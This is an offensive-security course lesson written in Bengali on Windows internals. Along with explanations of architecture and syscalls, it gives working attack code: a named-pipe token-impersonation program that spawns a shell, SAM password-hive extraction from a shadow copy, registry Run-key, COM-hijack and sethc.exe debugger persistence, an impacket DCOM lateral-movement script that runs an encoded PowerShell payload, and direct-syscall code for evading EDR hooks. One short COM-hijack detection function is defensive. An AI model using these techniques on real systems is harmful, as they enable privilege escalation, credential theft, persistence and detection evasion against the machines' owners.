# ক্লাস ০১: Windows Internals Deep Dive — Kernel, Registry, COM 🪟

> **লেভেল:** Elite | **পূর্বশর্ত:** v3 সম্পন্ন, C/C++ জ্ঞান, Assembly basics

---

## 🎯 এই ক্লাসে যা শিখব

- Windows kernel architecture ও execution model
- Object Manager, I/O Manager, Memory Manager internals
- Registry deep dive — hives, security descriptors
- COM/DCOM internals ও lateral movement
- User-mode ↔ Kernel-mode transition (syscalls)
- Windows API hooking ও detection evasion

---

## 🏗️ Windows Architecture — Layer by Layer

```
┌─────────────────────────────────────┐
│  User Applications (Ring 3)         │
│  Win32 API → NTDLL.dll → Syscall   │
├─────────────────────────────────────┤
│  Windows Subsystem (csrss.exe)      │
├─────────────────────────────────────┤
│  Executive (Ring 0)                 │
│  ┌──────────┬──────────┬─────────┐  │
│  │ I/O Mgr  │ Obj Mgr  │ Mem Mgr │  │
│  │ Proc Mgr │ Sec Ref  │ PnP Mgr │  │
│  └──────────┴──────────┴─────────┘  │
│  NT Kernel (ntoskrnl.exe)           │
├─────────────────────────────────────┤
│  Hardware Abstraction Layer (HAL)   │
└─────────────────────────────────────┘
```

---

## 🔬 Windows Object Manager

Windows-এ সবকিছু Object: Process, Thread, File, Registry Key, Event, Mutex...

### Object Structure (C)

```c
// কোনো Object-এর internal structure
typedef struct _OBJECT_HEADER {
    LONG_PTR PointerCount;
    LONG_PTR HandleCount;
    POBJECT_TYPE Type;
    UCHAR NameInfoOffset;
    UCHAR HandleInfoOffset;
    UCHAR QuotaInfoOffset;
    UCHAR Flags;
    // ...
    QUAD Body;          // Actual object data starts here
} OBJECT_HEADER, *POBJECT_HEADER;

// Object দেখতে WinDbg ব্যবহার করুন:
// !object \Device\HarddiskVolume1
// dt nt!_OBJECT_HEADER <address>
```

### Object ব্যবহার করে Attack

```c
// Named pipes তৈরি করে SYSTEM token চুরি
// Technique: Named Pipe Impersonation

#include <windows.h>
#include <stdio.h>

int main() {
    HANDLE hPipe;
    char pipeName[] = "\\\\.\\pipe\\MyEvilPipe";

    // Pipe তৈরি
    hPipe = CreateNamedPipe(
        pipeName,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_BYTE | PIPE_WAIT,
        1, 4096, 4096, 0, NULL
    );

    printf("[*] Pipe created: %s\n", pipeName);
    printf("[*] Waiting for victim to connect...\n");

    if (ConnectNamedPipe(hPipe, NULL)) {
        HANDLE hToken;

        // Victim এর token impersonate করুন
        if (ImpersonateNamedPipeClient(hPipe)) {
            OpenThreadToken(GetCurrentThread(),
                TOKEN_ALL_ACCESS, FALSE, &hToken);

            printf("[+] Got token! Launching shell...\n");

            // Impersonated context-এ shell চালু করুন
            STARTUPINFO si = {sizeof(si)};
            PROCESS_INFORMATION pi;
            CreateProcessWithTokenW(hToken, 0,
                L"cmd.exe", NULL, 0, NULL, NULL, &si, &pi);
        }
    }
    return 0;
}
```

---

## 📋 Registry Deep Dive

### Registry Hive Structure

```
HKEY_LOCAL_MACHINE (HKLM)
├── SYSTEM\CurrentControlSet\Services    ← Driver/Service config
├── SOFTWARE\Microsoft\Windows NT\...   ← System settings
├── SAM                                  ← Password hashes (SYSTEM only)
└── SECURITY                             ← LSA secrets

HKEY_CURRENT_USER (HKCU)
├── SOFTWARE\                            ← User app prefs
└── Environment                          ← User env vars
```

### Offline Registry Parsing (Python)

```python
#!/usr/bin/env python3
# pip install python-registry

from Registry import Registry
import sys

def parse_sam(sam_path):
    """SAM hive থেকে user info বের করুন"""
    reg = Registry.Registry(sam_path)

    try:
        users_key = reg.open("SAM\\Domains\\Account\\Users")

        for subkey in users_key.subkeys():
            if subkey.name() == "Names":
                for user in subkey.subkeys():
                    print(f"[+] User found: {user.name()}")
    except Exception as e:
        print(f"[-] Error: {e}")

# Volume Shadow Copy থেকে SAM extract করুন
# vssadmin create shadow /for=C:
# copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM .
parse_sam("SAM")
```

### Registry-based Persistence

```powershell
# Run key persistence (সবচেয়ে সাধারণ)
Set-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" `
    -Name "Updater" -Value "C:\Users\Public\backdoor.exe"

# COM Object Hijacking - বেশি stealth
# HKCU\Software\Classes\CLSID\{GUID}\InprocServer32
$guid = "{AFBF9F1A-8EE8-4C77-AF34-C647E37CA0D9}"
$regPath = "HKCU:\Software\Classes\CLSID\$guid\InprocServer32"
New-Item -Path $regPath -Force
Set-ItemProperty -Path $regPath -Name "(Default)" -Value "C:\evil.dll"
Set-ItemProperty -Path $regPath -Name "ThreadingModel" -Value "Apartment"

# Image File Execution Options (Debugger hijack)
# শুধু admin-এ কাজ করে কিন্তু powerful
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "cmd.exe"
```

---

## 🔌 COM/DCOM Internals

### COM Architecture

```
Client App
    ↓ CoCreateInstance(CLSID, ...)
COM Registry (HKCR\CLSID\{GUID})
    ↓ InProcServer32 / LocalServer32
COM Server DLL/EXE
    ↓ IUnknown::QueryInterface
Requested Interface
```

### DCOM Lateral Movement

```python
#!/usr/bin/env python3
# impacket ব্যবহার করে DCOM lateral movement

from impacket.dcerpc.v5.dcomrt import DCOMConnection
from impacket.dcerpc.v5.dcom import wmi
from impacket.dcerpc.v5.dtypes import NULL
import sys

def dcom_exec(target, username, password, domain, command):
    """DCOM দিয়ে remote command চালান"""

    dcom = DCOMConnection(
        target, username, password, domain,
        oxidResolver=True, doKerberos=False
    )

    try:
        iInterface = dcom.CoCreateInstanceEx(
            wmi.CLSID_WbemLevel1Login,
            wmi.IID_IWbemLevel1Login
        )

        iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
        iWbemServices = iWbemLevel1Login.NTLMLogin(
            '//./root/cimv2', NULL, NULL
        )

        iWbemLevel1Login.RemRelease()

        win32Process, _ = iWbemServices.GetObject('Win32_Process')
        win32Process.Create(command, 'C:\\', None)

        print(f"[+] Command executed: {command}")

    finally:
        dcom.disconnect()

# ব্যবহার:
dcom_exec("192.168.1.100", "admin", "Password1", "CORP",
          "powershell -enc <base64_payload>")
```

### COM Object Hijacking Detection

```powershell
# কোন COM objects HKCU-তে override করা হয়েছে খুঁজুন
function Find-COMHijacks {
    $hkcuClsids = Get-ChildItem "HKCU:\Software\Classes\CLSID" -ErrorAction SilentlyContinue
    $hklmClsids = Get-ChildItem "HKLM:\SOFTWARE\Classes\CLSID" -ErrorAction SilentlyContinue

    foreach ($clsid in $hkcuClsids) {
        $guid = $clsid.PSChildName
        $hklmMatch = $hklmClsids | Where-Object { $_.PSChildName -eq $guid }

        if ($hklmMatch) {
            Write-Host "[!] Potential COM Hijack: $guid" -ForegroundColor Red
            Write-Host "    HKCU Path: $($clsid.PSPath)"
        }
    }
}
Find-COMHijacks
```

---

## 🔧 Windows Syscall Internals

### Syscall Flow (x64)

```asm
; User-mode → Kernel-mode transition
; NtCreateFile উদাহরণ

; ntdll.dll এ:
NtCreateFile:
    mov r10, rcx           ; Save rcx (calling convention)
    mov eax, 55h           ; Syscall number (NtCreateFile = 0x55)
    test byte ptr [SharedUserData+0x308], 1
    jne short loc_KiFastSystemCall
    syscall                ; Ring 3 → Ring 0 transition
    ret

; Kernel-mode এ (ntoskrnl.exe):
; KiSystemCall64 handles the transition
; SSDT (System Service Descriptor Table) lookup
; Actual NtCreateFile implementation called
```

### Direct Syscall (EDR Bypass)

```c
// EDR hook bypass করতে direct syscall ব্যবহার করুন
// ntdll.dll এর hooking এড়িয়ে সরাসরি kernel-কে call করুন

// syscall.asm (x64)
extern NtAllocateVirtualMemory_syscall_number:DWORD

SysNtAllocateVirtualMemory PROC
    mov r10, rcx
    mov eax, [NtAllocateVirtualMemory_syscall_number]
    syscall
    ret
SysNtAllocateVirtualMemory ENDP

// C code
EXTERN_C NTSTATUS SysNtAllocateVirtualMemory(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

// Syscall number dynamically resolve করুন
DWORD GetSyscallNumber(LPCSTR funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    FARPROC pFunc = GetProcAddress(hNtdll, funcName);

    // mov eax, <syscall_num> instruction খুঁজুন
    // Pattern: 4C 8B D1 B8 ?? ?? 00 00
    BYTE* pBytes = (BYTE*)pFunc;
    if (pBytes[0] == 0x4C && pBytes[1] == 0x8B &&
        pBytes[2] == 0xD1 && pBytes[3] == 0xB8) {
        return *(DWORD*)(pBytes + 4);
    }
    return 0;
}
```

---

## 🛠️ Tools

| Tool                   | ব্যবহার               | Download                       |
| ---------------------- | --------------------- | ------------------------------ |
| **WinDbg Preview**     | Kernel debugging      | Microsoft Store                |
| **Process Hacker**     | Process/Handle viewer | processhacker.github.io        |
| **API Monitor**        | API call tracing      | rohitab.com                    |
| **Sysinternals Suite** | Complete toolkit      | live.sysinternals.com          |
| **PE-bear**            | PE file analysis      | github.com/hasherezade/pe-bear |
| **x64dbg**             | User-mode debugger    | x64dbg.com                     |
| **WinObj**             | Object namespace      | sysinternals                   |

---

## 💻 Lab Exercise

### Exercise 1: WinDbg দিয়ে Kernel Explore করুন

```
# WinDbg Local Kernel Debugging (Admin)
windbg -kl

# Commands:
!process 0 0          # সব process দেখুন
!object \Device       # Device objects দেখুন
dt nt!_EPROCESS       # EPROCESS structure
!token                # Current token
lm                    # Loaded modules
```

### Exercise 2: COM Hijacking

```powershell
# 1. Procmon দিয়ে COM loading trace করুন
# Filter: "Result is NAME NOT FOUND" AND "HKCU"
# এগুলো hijackable COM objects

# 2. একটি simple DLL তৈরি করুন
# 3. HKCU তে register করুন
# 4. Target application trigger করুন
```

---

## ✅ চেকলিস্ট

- [ ] Windows Executive layer বুঝতে পেরেছি
- [ ] Object Manager ও Handle table বুঝেছি
- [ ] Registry-based persistence implement করেছি
- [ ] COM Hijacking successfully করেছি
- [ ] Direct Syscall concept বুঝেছি
- [ ] WinDbg দিয়ে kernel explore করেছি
- [ ] DCOM lateral movement lab তৈরি করেছি
